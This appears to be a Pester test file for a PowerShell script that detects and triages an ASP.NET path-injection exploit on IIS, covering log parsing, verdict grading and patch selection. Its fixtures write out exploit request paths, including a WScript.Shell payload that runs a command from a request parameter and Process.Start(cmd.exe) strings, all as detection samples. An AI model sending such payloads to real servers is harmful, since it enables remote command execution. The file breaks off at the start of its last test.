# Run with Pester 5 or later: Invoke-Pester ./scripts/nemesiis
# Fixtures use documentation addresses and invented WinSxS build identifiers.

BeforeAll {
    $script:Check = Join-Path -Path $PSScriptRoot -ChildPath 'Invoke-NemesIISCheck.ps1'
    . $script:Check

    $script:Quote = [string][char]0x201D
    $script:Separator = [string][char]0x2028
    $script:WebAdmin = '/Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.00002.0_none_00000000000000b2/default.aspx'
    $code = @('#If+P=0', 'End+Sub', 'Shared+Sub+New', 'Dim+k=HttpContext.Current.Response',
        "Dim+n=CreateObject($($script:Quote)WScript.Shell$($script:Quote))",
        "n.Run(HttpContext.Current.Request($($script:Quote)c$($script:Quote)),0,False)", 'k.End', 'End+Sub') -join $script:Separator
    $script:BlindStem = '/(X(A))/:' + $script:Quote + ',1)' + $script:Separator + $code + '/.../.../.../.../.../...' + $script:WebAdmin + '/' + ('s' * 39) + '/..'
    $script:StoredStem = '/:%E2%80%9D,1)%E2%80%A8Dim+psi=New+System.Diagnostics.ProcessStartInfo()%E2%80%A8r.End/.../.../.../.../.../...' + $script:WebAdmin
    $script:Fields = '#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip cs(User-Agent) cs(Referer) sc-status sc-substatus sc-win32-status time-taken X-Forwarded-For'

    function New-LogLine {
        param([string]$Time, [string]$Method, [string]$Stem, [string]$Client, [int]$Status, [int]$Taken, [string]$Forwarded = '-', [string]$Query = '-', [string]$Date = '2026-12-09')
        return "$Date $Time 198.51.100.30 $Method $Stem $Query 80 - $Client - - $Status 0 0 $Taken $Forwarded"
    }

    function New-Evidence {
        # Builds a directory of collected evidence. -Outcome selects which exploit requests are logged.
        param([string]$Root, [ValidateSet('executed', 'answered', 'attempted', 'clean')][string]$Outcome)
        $logs = New-Item -ItemType Directory -Force -Path (Join-Path $Root 'LogFiles/W3SVC1')
        $lines = @('#Software: Microsoft Internet Information Services 10.0', $script:Fields,
            (New-LogLine -Time '08:00:00' -Method 'GET' -Stem '/default.aspx' -Client '192.0.2.10' -Status 200 -Taken 15),
            (New-LogLine -Time '08:00:01' -Method 'GET' -Stem '/(S(abcdefghijklmnopqrstuvwx))/default.aspx' -Client '192.0.2.10' -Status 302 -Taken 4),
            (New-LogLine -Time '08:00:02' -Method 'GET' -Stem '/search' -Query 'q=total(items,1)' -Client '192.0.2.10' -Status 200 -Taken 9))
        if ($Outcome -ne 'clean') {
            $lines += New-LogLine -Date '2026-10-01' -Time '09:00:00' -Method 'POST' -Stem $script:BlindStem -Client '192.0.2.99' -Status 200 -Taken 3000
            $lines += New-LogLine -Time '09:00:00' -Method 'POST' -Stem $script:BlindStem -Client '198.51.100.20' -Status 404 -Taken 12 -Forwarded '192.0.2.60'
            $lines += New-LogLine -Time '09:00:05' -Method 'POST' -Stem $script:BlindStem -Client '198.51.100.20' -Status 500 -Taken 17 -Forwarded '192.0.2.60'
            $lines += New-LogLine -Time '09:00:20' -Method 'GET' -Stem '/' -Client '91.224.92.155' -Status 200 -Taken 6
        }
        if ($Outcome -eq 'executed' -or $Outcome -eq 'answered') {
            $lines += New-LogLine -Time '09:00:03' -Method 'POST' -Stem $script:BlindStem -Client '198.51.100.20' -Status 200 -Taken 3350 -Forwarded '192.0.2.61'
            $lines += New-LogLine -Time '09:01:00' -Method 'GET' -Stem $script:StoredStem -Client '192.0.2.71' -Status 200 -Taken 1900
        }
        [System.IO.File]::WriteAllLines((Join-Path $logs 'u_ex261209.log'), $lines, (New-Object System.Text.UTF8Encoding($false)))

        $pages = New-Item -ItemType Directory -Force -Path (Join-Path $Root 'Temporary ASP.NET Files/root/1a2b3c4d/5e6f7a8b')
        Set-Content -LiteralPath (Join-Path $pages 'default.aspx.aaaa1111.compiled') -Encoding UTF8 -Value '<preserve resultType="3" virtualPath="/default.aspx" assembly="App_Web_default.aspx.aaaa1111.q1w2e3r4" type="ASP.default_aspx" />'
        [System.IO.File]::WriteAllBytes((Join-Path $pages 'App_Web_default.aspx.aaaa1111.q1w2e3r4.dll'), [System.Text.Encoding]::Unicode.GetBytes('An ordinary page with a Welcome label'))
        if ($Outcome -eq 'executed') {
            $record = '<preserve resultType="3" virtualPath="/:' + $script:Quote + ',1)' + $script:Separator + 'r.End/.../.../...' + $script:WebAdmin + '" assembly="App_Web_default.aspx.bbbb2222.z9y8x7w6" type="ASP.default_aspx" />'
            [System.IO.File]::WriteAllText((Join-Path $pages 'default.aspx.bbbb2222.compiled'), $record, (New-Object System.Text.UTF8Encoding($false)))
            # Strings in a compiled page are UTF-16 and need not start on an even offset.
            $marker = [byte[]](1, 2, 3) + [System.Text.Encoding]::Unicode.GetBytes('X-Marker') + [byte[]](0, 0) + [System.Text.Encoding]::Unicode.GetBytes('hackedhacked')
            [System.IO.File]::WriteAllBytes((Join-Path $pages 'App_Web_default.aspx.bbbb2222.z9y8x7w6.dll'), $marker)
            $command = [System.Text.Encoding]::ASCII.GetBytes('ProcessStartInfo') + [byte[]](0, 9) + [System.Text.Encoding]::Unicode.GetBytes('NEMESIIS-R') + [byte[]](0, 0) + [System.Text.Encoding]::Unicode.GetBytes('cmd.exe')
            [System.IO.File]::WriteAllBytes((Join-Path $pages 'App_Web_default.aspx.cccc3333.m5n6b7v8.dll'), $command)
        }

        $temp = New-Item -ItemType Directory -Force -Path (Join-Path $Root 'Temp')
        Set-Content -LiteralPath (Join-Path $temp 'output.txt') -Value 'ordinary'
        Set-Content -LiteralPath (Join-Path $temp 'o_toolongname.txt') -Value 'ordinary'
        if ($Outcome -eq 'executed') { Set-Content -LiteralPath (Join-Path $temp 'o_Ab12Cd.txt') -NoNewline -Value 'done!' }

        $site = New-Item -ItemType Directory -Force -Path (Join-Path $Root 'wwwroot')
        Set-Content -LiteralPath (Join-Path $site 'web.config') -Value '<configuration><connectionStrings><add name="db" connectionString="Server=db;Password=fixture-db-secret" /></connectionStrings><system.web><machineKey validationKey="fixture-key" /></system.web></configuration>'
        $config = @"
<configuration><system.applicationHost>
  <applicationPools>
    <add name="DefaultAppPool" />
    <add name="Payroll"><processModel identityType="SpecificUser" userName="EXAMPLE\svc-web" password="fixture-pool-secret" /></add>
  </applicationPools>
  <sites>
    <site name="Default Web Site" id="1">
      <application path="/"><virtualDirectory path="/" physicalPath="$($site.FullName)" /></application>
      <bindings><binding protocol="http" bindingInformation="*:80:" /></bindings>
    </site>
    <siteDefaults><logFile directory="$(Join-Path $Root 'LogFiles')" /></siteDefaults>
  </sites>
</system.applicationHost></configuration>
"@
        Set-Content -LiteralPath (Join-Path $Root 'applicationHost.config') -Value $config
    }

    function New-HostState {
        # The patch state of a Windows Server 2022 host on .NET Framework 4.8, as the live reader reports it.
        param([string]$Build, [bool]$Pending)
        return [pscustomobject]@{
            ProductName = 'Windows Server 2022 Datacenter'; InstallationType = 'Server'; Build = 20348; DisplayVersion = '21H2'
            Platform = 'Windows Server 2022'; FrameworkFamily = '4.8'; FrameworkRelease = 528449; Framework35 = $false
            InstalledV4 = $Build; InstalledV2 = ''; PendingReboot = $Pending; IisInstalled = $true; WebAdminFolders = 1
            Patch = (Get-NemesIISPatchState -Platform 'Windows Server 2022' -Family '4.8' -HasFramework35 $false -InstalledV4 $Build -InstalledV2 '')
        }
    }

    function Get-ReportText {
        # The console report for collected evidence, with the patch state a live run would have read.
        param([string]$Root, $HostState)
        $report = Invoke-NemesIISAssessment -SinceUtc ([datetime]'2026-12-01') -Live $false -Elevated $false -AspNetTempPath @((Join-Path $Root 'Temporary ASP.NET Files')) `
            -WindowsTempPath (Join-Path $Root 'Temp') -AppHostConfigPath (Join-Path $Root 'applicationHost.config')
        $report.HostState = $HostState
        return (Write-NemesIISReport -Report $report 6>&1 | Out-String)
    }

    function Add-HeavyEvidence {
        # Far more findings than a remote-management tool keeps: long paths, many pages, files, accounts and secrets.
        param([string]$Root)
        $log = Get-ChildItem -LiteralPath (Join-Path $Root 'LogFiles/W3SVC1') -Filter '*.log' | Select-Object -First 1
        $lines = foreach ($index in 1..300) { New-LogLine -Time ('10:{0:D2}:{1:D2}' -f ($index % 60), ($index % 60)) -Method 'POST' -Stem ($script:BlindStem + ('a' * 300) + $index) -Client ('192.0.2.{0}' -f (100 + $index % 100)) -Status 200 -Taken 2000 }
        [System.IO.File]::AppendAllLines($log.FullName, [string[]]$lines)
        $pages = Get-ChildItem -LiteralPath (Join-Path $Root 'Temporary ASP.NET Files') -Recurse -Filter 'App_Web_default.aspx.bbbb2222.*.dll' | Select-Object -First 1
        foreach ($index in 1..60) { Copy-Item -LiteralPath $pages.FullName -Destination (Join-Path $pages.DirectoryName ('App_Web_default.aspx.d{0:D7}.x.dll' -f $index)) }
        foreach ($index in 1..40) { Set-Content -LiteralPath (Join-Path $Root ('Temp/o_{0:D6}.txt' -f $index)) -Value 'done!' }
        $pools = ''
        $sites = ''
        foreach ($index in 1..30) {
            $folder = New-Item -ItemType Directory -Force -Path (Join-Path $Root ('sites/application-with-a-long-name-{0:D2}/wwwroot' -f $index))
            Set-Content -LiteralPath (Join-Path $folder 'web.config') -Value '<configuration><connectionStrings><add name="db" connectionString="Password=fixture-heavy-secret" /></connectionStrings></configuration>'
            $pools += '<add name="Pool{0}"><processModel identityType="SpecificUser" userName="EXAMPLE\svc-application-{0}" password="fixture-heavy-secret" /></add>' -f $index
            $sites += '<site name="Site{0}" id="{0}"><application path="/"><virtualDirectory path="/" physicalPath="{1}" userName="EXAMPLE\content-{0}" password="fixture-heavy-secret" /></application></site>' -f $index, $folder.FullName
        }
        Set-Content -LiteralPath (Join-Path $Root 'applicationHost.config') -Value ('<configuration><system.applicationHost><applicationPools>{0}</applicationPools><sites>{1}<siteDefaults><logFile directory="{2}" /></siteDefaults></sites></system.applicationHost></configuration>' -f $pools, $sites, (Join-Path $Root 'LogFiles'))
    }

    function Invoke-Check {
        # Runs the script as a user would and returns its exit code, console text and report.
        param([string]$Root, [string[]]$Extra = @())
        $json = Join-Path $Root 'report.json'
        $arguments = @('-NoLogo', '-NoProfile', '-File', $script:Check, '-Offline', '-Since', '2026-12-01',
            '-AspNetTempPath', (Join-Path $Root 'Temporary ASP.NET Files'), '-WindowsTempPath', (Join-Path $Root 'Temp'),
            '-AppHostConfigPath', (Join-Path $Root 'applicationHost.config'), '-JsonPath', $json) + $Extra
        $text = (& (Get-Process -Id $PID).Path @arguments *>&1 | Out-String)
        return [pscustomobject]@{ Exit = $LASTEXITCODE; Text = $text; Json = (Get-Content -LiteralPath $json -Raw); Report = (Get-Content -LiteralPath $json -Raw | ConvertFrom-Json) }
    }
}

Describe 'Exploit path recognition' {
    It 'recognises <Name>' -ForEach @(
        @{ Name = 'the captured request'; Path = { $script:BlindStem }; Expected = 'injection prefix and WinSxS webadmin page' }
        @{ Name = 'a percent-encoded prefix without a cookieless token'; Path = { $script:StoredStem }; Expected = 'injection prefix and WinSxS webadmin page' }
        @{ Name = 'an ASCII quote prefix'; Path = { '/:",1)/default.aspx' }; Expected = 'injection prefix' }
        @{ Name = 'the WinSxS page alone'; Path = { '/.../.../...' + $script:WebAdmin }; Expected = 'WinSxS webadmin page' }
    ) {
        Test-NemesIISExploitPath -Path (& $Path) | Should -Be $Expected
    }

    It 'ignores <Name>' -ForEach @(
        @{ Name = 'an ordinary cookieless session'; Path = '/(S(abcdefghijklmnopqrstuvwx))/default.aspx' }
        @{ Name = 'an ordinary page'; Path = '/reports/summary.aspx' }
        @{ Name = 'a colon later in the path'; Path = '/api/items:batch(2,1)' }
    ) {
        Test-NemesIISExploitPath -Path $Path | Should -Be ''
    }

    It 'reads what the payload does from the logged path' {
        Get-NemesIISCapability -Text $script:BlindStem | Should -Be 'command execution, out-of-band input'
        Get-NemesIISCapability -Text $script:StoredStem | Should -Be 'command execution'
        Get-NemesIISCapability -Text 'r.Headers("X-Marker")="hackedhacked"' | Should -Be 'marker only'
    }
}

Describe 'Fix selection' {
    It 'carries the twenty rows of the advisory with parseable builds' {
        $script:NemesIISFixTable.Count | Should -Be 20
        foreach ($row in $script:NemesIISFixTable) {
            $row.Kb | Should -Match '^\d{7}$'
            ($row.V2Fixed + $row.V4Fixed) | Should -Not -BeNullOrEmpty
            foreach ($build in @($row.V2Fixed, $row.V4Fixed) | Where-Object { $_ }) { { [version]$build } | Should -Not -Throw }
        }
    }

    It 'names the platform as <Expected>' -ForEach @(
        @{ Type = 'Server'; Build = 26100; Display = '24H2'; Expected = 'Windows Server 2025' }
        @{ Type = 'Client'; Build = 26100; Display = '24H2'; Expected = 'Windows 11 version 24H2' }
        @{ Type = 'Server Core'; Build = 20348; Display = '21H2'; Expected = 'Windows Server 2022' }
        @{ Type = 'Server'; Build = 14393; Display = ''; Expected = 'Windows Server 2016' }
        @{ Type = 'Client'; Build = 19045; Display = '22H2'; Expected = 'Windows 10 version 22H2' }
    ) {
        Resolve-NemesIISPlatform -InstallationType $Type -Build $Build -DisplayVersion $Display | Should -Be $Expected
    }

    It 'does not name a platform the advisory omits' {
        Resolve-NemesIISPlatform -InstallationType 'Server' -Build 9600 -DisplayVersion '' | Should -Be ''
        (Get-NemesIISPatchState -Platform '' -Family '4.8' -HasFramework35 $false -InstalledV4 '4.8.4800.0' -InstalledV2 '').State | Should -Be 'NotListed'
    }

    It 'maps release <Release> to <Expected>' -ForEach @(
        @{ Release = 533320; Expected = '4.8.1' }, @{ Release = 533319; Expected = '4.8' }, @{ Release = 528040; Expected = '4.8' },
        @{ Release = 461808; Expected = '4.7.2' }, @{ Release = 394802; Expected = '4.6.2' }, @{ Release = 394801; Expected = 'older than 4.6.2' }
    ) {
        Resolve-NemesIISFrameworkFamily -Release $Release | Should -Be $Expected
    }

    It 'reports <State> for <Name>' -ForEach @(
        @{ Name = 'an unpatched Server 2022 on 4.8'; Platform = 'Windows Server 2022'; Family = '4.8'; Has35 = $false; V4 = '4.8.4812.0'; V2 = ''; State = 'Vulnerable'; Kb = @('5137287') }
        @{ Name = 'a Server 2022 exactly at the fixed build'; Platform = 'Windows Server 2022'; Family = '4.8'; Has35 = $false; V4 = '4.8.4813.0'; V2 = ''; State = 'Patched'; Kb = @() }
        @{ Name = 'a later cumulative update'; Platform = 'Windows Server 2022'; Family = '4.8.1'; Has35 = $true; V4 = '4.8.9400.0'; V2 = '2.0.50727.9200'; State = 'Patched'; Kb = @() }
        @{ Name = '4.8.1 below its own fixed build though above the 4.8 one'; Platform = 'Windows Server 2022'; Family = '4.8.1'; Has35 = $false; V4 = '4.8.9300.0'; V2 = ''; State = 'Vulnerable'; Kb = @('5137284') }
        @{ Name = 'a patched 4.8 with an unpatched 3.5'; Platform = 'Windows Server 2022'; Family = '4.8'; Has35 = $true; V4 = '4.8.4813.0'; V2 = '2.0.50727.9100'; State = 'Vulnerable'; Kb = @('5137287') }
        @{ Name = 'Server 2016 on 4.8 whose 3.5 fix is in another package'; Platform = 'Windows Server 2016'; Family = '4.8'; Has35 = $true; V4 = '4.8.4813.0'; V2 = '2.0.50727.8900'; State = 'Vulnerable'; Kb = @('5134786') }
        @{ Name = 'Server 2016 on 4.8 needing both packages'; Platform = 'Windows Server 2016'; Family = '4.8'; Has35 = $true; V4 = '4.8.4000.0'; V2 = '2.0.50727.8900'; State = 'Vulnerable'; Kb = @('5137295', '5134786') }
        @{ Name = 'Server 2019 on 4.7.2'; Platform = 'Windows Server 2019'; Family = '4.7.2'; Has35 = $false; V4 = '4.7.4100.0'; V2 = ''; State = 'Vulnerable'; Kb = @('5137290') }
        @{ Name = 'a framework version the advisory does not pair with the platform'; Platform = 'Windows Server 2025'; Family = '4.8'; Has35 = $false; V4 = '4.8.4000.0'; V2 = ''; State = 'NoMatchingRow'; Kb = @() }
        @{ Name = 'a build that could not be read'; Platform = 'Windows Server 2022'; Family = '4.8'; Has35 = $false; V4 = ''; V2 = ''; State = 'Unknown'; Kb = @() }
    ) {
        $result = Get-NemesIISPatchState -Platform $Platform -Family $Family -HasFramework35 $Has35 -InstalledV4 $V4 -InstalledV2 $V2
        $result.State | Should -Be $State
        @($result.RequiredKb) | Should -Be $Kb
    }
}

Describe 'Patch refusal' {
    It 'never patches a compromised host, even with -Force' {
        foreach ($force in @($false, $true)) {
            Get-NemesIISPatchRefusal -Verdict 'COMPROMISED' -Force $force -Live $true -Elevated $true -PatchState 'Vulnerable' -HasPackage $true | Should -Match 'compromised and patching will not fix it'
        }
    }

    It 'patches a <Verdict> host only with -Force' -ForEach @(@{ Verdict = 'SUSPECTED' }, @{ Verdict = 'LIKELY_COMPROMISED' }) {
        Get-NemesIISPatchRefusal -Verdict $Verdict -Force $false -Live $true -Elevated $true -PatchState 'Vulnerable' -HasPackage $false | Should -Match '^REFUSED'
        Get-NemesIISPatchRefusal -Verdict $Verdict -Force $true -Live $true -Elevated $true -PatchState 'Vulnerable' -HasPackage $false | Should -Be ''
    }

    It 'patches a vulnerable host with verdict <Verdict>' -ForEach @(@{ Verdict = 'TARGETED' }, @{ Verdict = 'NO_EVIDENCE' }) {
        Get-NemesIISPatchRefusal -Verdict $Verdict -Force $false -Live $true -Elevated $true -PatchState 'Vulnerable' -HasPackage $false | Should -Be ''
    }

    It 'does not install when <Name>' -ForEach @(
        @{ Name = 'the host is already fixed'; Live = $true; Elevated = $true; State = 'Patched'; Package = $false }
        @{ Name = 'the session is not elevated'; Live = $true; Elevated = $false; State = 'Vulnerable'; Package = $false }
        @{ Name = 'the evidence is offline'; Live = $false; Elevated = $false; State = ''; Package = $false }
        @{ Name = 'no update is known and no package was given'; Live = $true; Elevated = $true; State = 'NotListed'; Package = $false }
    ) {
        Get-NemesIISPatchRefusal -Verdict 'NO_EVIDENCE' -Force $false -Live $Live -Elevated $Elevated -PatchState $State -HasPackage $Package | Should -Not -Be ''
    }

    It 'grades the evidence' {
        Get-NemesIISVerdict -Executed 1 -Compiled 0 -MarkerFiles 0 -ShellChildren 0 -UnknownOutcome 0 -Attempts 5 | Should -Be 'LIKELY_COMPROMISED'
        Get-NemesIISVerdict -Executed 1 -Compiled 0 -MarkerFiles 1 -ShellChildren 0 -UnknownOutcome 0 -Attempts 5 | Should -Be 'COMPROMISED'
        Get-NemesIISVerdict -Executed 1 -Compiled 0 -MarkerFiles 0 -ShellChildren 1 -UnknownOutcome 0 -Attempts 5 | Should -Be 'COMPROMISED'
        Get-NemesIISVerdict -Executed 0 -Compiled 1 -MarkerFiles 0 -ShellChildren 0 -UnknownOutcome 0 -Attempts 0 | Should -Be 'COMPROMISED'
        Get-NemesIISVerdict -Executed 0 -Compiled 0 -MarkerFiles 1 -ShellChildren 0 -UnknownOutcome 0 -Attempts 0 | Should -Be 'SUSPECTED'
        Get-NemesIISVerdict -Executed 0 -Compiled 0 -MarkerFiles 0 -ShellChildren 2 -UnknownOutcome 0 -Attempts 9 | Should -Be 'SUSPECTED'
        Get-NemesIISVerdict -Executed 0 -Compiled 0 -MarkerFiles 0 -ShellChildren 0 -UnknownOutcome 1 -Attempts 1 | Should -Be 'SUSPECTED'
        Get-NemesIISVerdict -Executed 0 -Compiled 0 -MarkerFiles 0 -ShellChildren 0 -UnknownOutcome 0 -Attempts 9 | Should -Be 'TARGETED'
        Get-NemesIISVerdict -Executed 0 -Compiled 0 -MarkerFiles 0 -ShellChildren 0 -UnknownOutcome 0 -Attempts 0 | Should -Be 'NO_EVIDENCE'
    }

    It 'does not call an exploit request a failure when the log carries no status' {
        $log = Join-Path $TestDrive 'headerless.log'
        [System.IO.File]::WriteAllLines($log, @("request=$($script:StoredStem) client=192.0.2.71"))
        $found = Find-NemesIISLogEvidence -File @($log) -SinceUtc ([datetime]'2026-12-01')
        $found.Total | Should -Be 1
        $found.ByStatus['unknown'] | Should -Be 1
    }

    It 'reads inherited pool accounts and every configured log location' {
        $config = Join-Path $TestDrive 'inherit.config'
        Set-Content -LiteralPath $config -Value '<configuration><system.applicationHost><applicationPools><applicationPoolDefaults><processModel identityType="SpecificUser" userName="EXAMPLE\svc-default" password="fixture-default-secret" /></applicationPoolDefaults><add name="Inherits" /><add name="Own"><processModel identityType="NetworkService" /></add></applicationPools><sites><site name="A" id="1"><logFile directory="/var/log/site-a" /></site></sites><log><centralW3CLogFile directory="/var/log/central" /></log></system.applicationHost></configuration>'
        $read = Get-NemesIISConfiguration -Path $config
        @($read.AppPools | ForEach-Object { '{0}={1}/{2}' -f $_.Name, $_.Identity, $_.UserName }) | Should -Be @('Inherits=SpecificUser/EXAMPLE\svc-default', 'Own=NetworkService/')
        $read.LogDirectories | Should -Contain '/var/log/site-a'
        $read.LogDirectories | Should -Contain '/var/log/central'
        ($read | ConvertTo-Json -Depth 6) | Should -Not -Match 'fixture-default-secret'
    }
}

Describe 'Patch advice' {
    It 'advises <Expected> when the host is <Name>' -ForEach @(
        @{ Name = 'below the fixed build'; Build = '4.8.4700.0'; Pending = $false; Expected = 'install' }
        @{ Name = 'at the fixed build'; Build = '4.8.4813.0'; Pending = $false; Expected = 'patched' }
        @{ Name = 'at the fixed build with a restart pending'; Build = '4.8.4813.0'; Pending = $true; Expected = 'restart' }
        @{ Name = 'below the fixed build with a restart pending'; Build = '4.8.4700.0'; Pending = $true; Expected = 'restart-check' }
    ) {
        Get-NemesIISPatchAdvice -HostState (New-HostState -Build $Build -Pending $Pending) | Should -Be $Expected
    }

    It 'advises confirming the fix when the patch state was not read' {
        Get-NemesIISPatchAdvice -HostState $null | Should -Be 'unknown'
    }

    Context 'for a host that was only attempted' {
        BeforeAll {
            $script:Attempted = Join-Path $TestDrive 'advice'
            New-Evidence -Root $script:Attempted -Outcome 'attempted'
        }

        It 'does not tell a patched host to patch' {
            $text = Get-ReportText -Root $script:Attempted -HostState (New-HostState -Build '4.8.4813.0' -Pending $false)
            $text | Should -Match 'VERDICT: TARGETED'
            $text | Should -Match 'these requests would now fail'
            $text | Should -Match 'Nothing to install'
            $text | Should -Not -Match 'Patch now'
            $text | Should -Not -Match 'Install the update'
        }

        It 'tells a host whose fix waits for a restart to restart' {
            $text = Get-ReportText -Root $script:Attempted -HostState (New-HostState -Build '4.8.4813.0' -Pending $true)
            $text | Should -Match 'waits for a restart'
            $text | Should -Match 'Restart this host to finish installing the fix'
            $text | Should -Not -Match 'Patch now'
        }

        It 'tells a host whose update waits for a restart to restart and check again, not to patch' {
            $text = Get-ReportText -Root $script:Attempted -HostState (New-HostState -Build '4.8.4700.0' -Pending $true)
            $text | Should -Match 'A restart is pending\. Restart, then check again'
            $text | Should -Match 'Run this script again after the restart'
            $text | Should -Match 'below fixed build, restart pending'
            $text | Should -Not -Match 'Patch now'
            $text | Should -Not -Match 'Install the update and restart'
        }

        It 'tells an unpatched host to patch' {
            $text = Get-ReportText -Root $script:Attempted -HostState (New-HostState -Build '4.8.4700.0' -Pending $false)
            $text | Should -Match 'Patch now'
            $text | Should -Match 'Install the update and restart'
        }

        It 'asks for confirmation when the patch state is unknown' {
            $text = Get-ReportText -Root $script:Attempted -HostState $null
            $text | Should -Match 'Confirm the fix is installed'
            $text | Should -Not -Match 'Patch now'
            $text | Should -Not -Match 'Nothing to install'
        }
    }
}

Describe 'Held output' {
    AfterEach {
        $script:NemesIISOutput = $null
        $script:NemesIISLineLimit = 0
    }

    It 'shortens each line to the limit' {
        $script:NemesIISOutput = New-Object System.Collections.Generic.List[object]
        $script:NemesIISLineLimit = 50
        Write-NemesIISLine -Text ('x' * 400)
        $script:NemesIISOutput[0][0].Length | Should -Be 50
        $script:NemesIISOutput[0][0] | Should -Match '\.\.\.$'
    }

    It 'keeps the start and the end within the budget and says what it dropped' {
        $script:NemesIISOutput = New-Object System.Collections.Generic.List[object]
        Write-NemesIISLine -Text 'RESULT: first'
        foreach ($index in 1..400) { Write-NemesIISLine -Text ('middle line {0} {1}' -f $index, ('y' * 60)) }
        Write-NemesIISLine -Text 'RESULT: last'
        $text = (Write-NemesIISHeld -Budget 4000 6>&1 | Out-String)
        [System.Text.Encoding]::UTF8.GetByteCount($text) | Should -BeLessOrEqual 4000
        $lines = @($text -split '\r?\n' | Where-Object { $_ })
        $lines[0] | Should -Be 'RESULT: first'
        $lines[-1] | Should -Be 'RESULT: last'
        @($lines | Where-Object { $_ -match '^\[\.\.\. \d+ lines omitted' }).Count | Should -Be 1
        $script:NemesIISOutput | Should -BeNullOrEmpty
    }

    It 'writes everything when it fits' {
        $script:NemesIISOutput = New-Object System.Collections.Generic.List[object]
        foreach ($index in 1..5) { Write-NemesIISLine -Text ('line {0}' -f $index) }
        @((Write-NemesIISHeld -Budget 4000 6>&1 | Out-String) -split '\r?\n' | Where-Object { $_ }) | Should -Be @('line 1', 'line 2', 'line 3', 'line 4', 'line 5')
    }
}

Describe 'Exit codes' {
    It 'returns <Expected> for <Verdict> with patch state <State> in <Mode> mode' -ForEach @(
        @{ Verdict = 'NO_EVIDENCE'; State = 'Vulnerable'; Mode = 'Verdict'; Expected = 0 }
        @{ Verdict = 'TARGETED'; State = 'Patched'; Mode = 'Verdict'; Expected = 1 }
        @{ Verdict = 'SUSPECTED'; State = 'Patched'; Mode = 'Verdict'; Expected = 2 }
        @{ Verdict = 'LIKELY_COMPROMISED'; State = 'Patched'; Mode = 'Verdict'; Expected = 3 }
        @{ Verdict = 'COMPROMISED'; State = 'Patched'; Mode = 'Verdict'; Expected = 4 }
        @{ Verdict = 'NO_EVIDENCE'; State = 'Patched'; Mode = 'Attention'; Expected = 0 }
        @{ Verdict = 'NO_EVIDENCE'; State = 'Vulnerable'; Mode = 'Attention'; Expected = 5 }
        @{ Verdict = 'NO_EVIDENCE'; State = 'NotListed'; Mode = 'Attention'; Expected = 6 }
        @{ Verdict = 'NO_EVIDENCE'; State = 'Unknown'; Mode = 'Attention'; Expected = 6 }
        @{ Verdict = 'NO_EVIDENCE'; State = ''; Mode = 'Attention'; Expected = 6 }
        @{ Verdict = 'TARGETED'; State = 'Patched'; Mode = 'Attention'; Expected = 1 }
        @{ Verdict = 'TARGETED'; State = 'Vulnerable'; Mode = 'Attention'; Expected = 1 }
        @{ Verdict = 'SUSPECTED'; State = 'Vulnerable'; Mode = 'Attention'; Expected = 2 }
        @{ Verdict = 'LIKELY_COMPROMISED'; State = ''; Mode = 'Attention'; Expected = 3 }
        @{ Verdict = 'COMPROMISED'; State = 'Vulnerable'; Mode = 'Attention'; Expected = 4 }
    ) {
        Get-NemesIISExitCode -Verdict $Verdict -Mode $Mode -PatchState $State | Should -Be $Expected
    }
}

Describe 'Log formats' {
    It 'reads the IIS log format, including a target that contains a comma and a space' {
        $line = "91.224.92.155, -, 12/9/2026, 9:01:00, W3SVC1, WEB, 198.51.100.30, 1900, 512, 300, 500, 0, GET, /:%E2%80%9D,1)%E2%80%A8System.Diagnostics.Process.Start(cmd.exe, x)/.../.../...$($script:WebAdmin), -,"
        $read = ConvertFrom-NemesIISLegacyLogLine -Line $line
        $read.Format | Should -Be 'IIS'
        $read.Field['sc-status'] | Should -Be '500'
        $read.Field['c-ip'] | Should -Be '91.224.92.155'
        $read.Field['time-taken'] | Should -Be '1900'
        $read.Field['cs-uri-stem'] | Should -Match '^/:%E2%80%9D,1\).*Start\(cmd\.exe, x\)/.*default\.aspx$'
        $read.Stamp | Should -Be ([datetime]::ParseExact('12/9/2026 9:01:00', 'M/d/yyyy H:mm:ss', [System.Globalization.CultureInfo]::InvariantCulture).ToUniversalTime().ToString('yyyy-MM-dd HH:mm:ss'))
    }

    It 'reads the NCSA log format and converts its time to UTC' {
        $line = '79.133.42.141 - - [09/Dec/2026:04:01:00 -0500] "GET /:%22,1)/.../.../...' + $script:WebAdmin + '?x=1 HTTP/1.1" 200 12'
        $read = ConvertFrom-NemesIISLegacyLogLine -Line $line
        $read.Format | Should -Be 'NCSA'
        $read.Stamp | Should -Be '2026-12-09 09:01:00'
        $read.Field['sc-status'] | Should -Be '200'
        $read.Field['cs-method'] | Should -Be 'GET'
        $read.Field['cs-uri-stem'] | Should -Be ('/:%22,1)/.../.../...' + $script:WebAdmin)
    }

    It 'returns nothing for a line in neither format' {
        ConvertFrom-NemesIISLegacyLogLine -Line 'request=/ client=192.0.2.1' | Should -BeNullOrEmpty
    }

    It 'finds exploit requests, their outcome and known sources in IIS and NCSA logs, inside the period only' {
        $iis = Join-Path $TestDrive 'u_in261209.log'
        [System.IO.File]::WriteAllLines($iis, @(
                "192.0.2.10, -, 11/1/2026, 9:00:00, W3SVC1, WEB, 198.51.100.30, 1900, 512, 300, 200, 0, GET, /:%22,1)/x, -,",
                "192.0.2.10, -, 12/9/2026, 9:00:00, W3SVC1, WEB, 198.51.100.30, 15, 512, 300, 200, 0, GET, /default.aspx, -,",
                "91.224.92.155, -, 12/9/2026, 9:01:00, W3SVC1, WEB, 198.51.100.30, 1900, 512, 300, 500, 0, GET, /:%E2%80%9D,1)/.../.../...$($script:WebAdmin), -,"))
        $ncsa = Join-Path $TestDrive 'nc261209.log'
        [System.IO.File]::WriteAllLines($ncsa, @(
                '192.0.2.10 - - [09/Dec/2026:04:00:00 -0500] "GET /default.aspx HTTP/1.1" 200 120',
                ('192.0.2.71 - - [09/Dec/2026:04:02:00 -0500] "POST ' + $script:StoredStem + ' HTTP/1.1" 404 1885')))
        $found = Find-NemesIISLogEvidence -File @($iis, $ncsa) -SinceUtc ([datetime]'2026-12-01')
        $found.Total | Should -Be 2
        $found.ByStatus['500'] | Should -Be 1
        $found.ByStatus['404'] | Should -Be 1
        $found.ByStatus.ContainsKey('unknown') | Should -BeFalse
        $found.KnownSources['91.224.92.155'].Requests | Should -Be 1
        $found.Formats['IIS'] | Should -Be 1
        $found.Formats['NCSA'] | Should -Be 1
        $found.Earliest | Should -Not -BeNullOrEmpty
    }
}

Describe 'Missing IIS logs' {
    It 'says why no log could be examined, and flags it in the verdict and the RESULT line' {
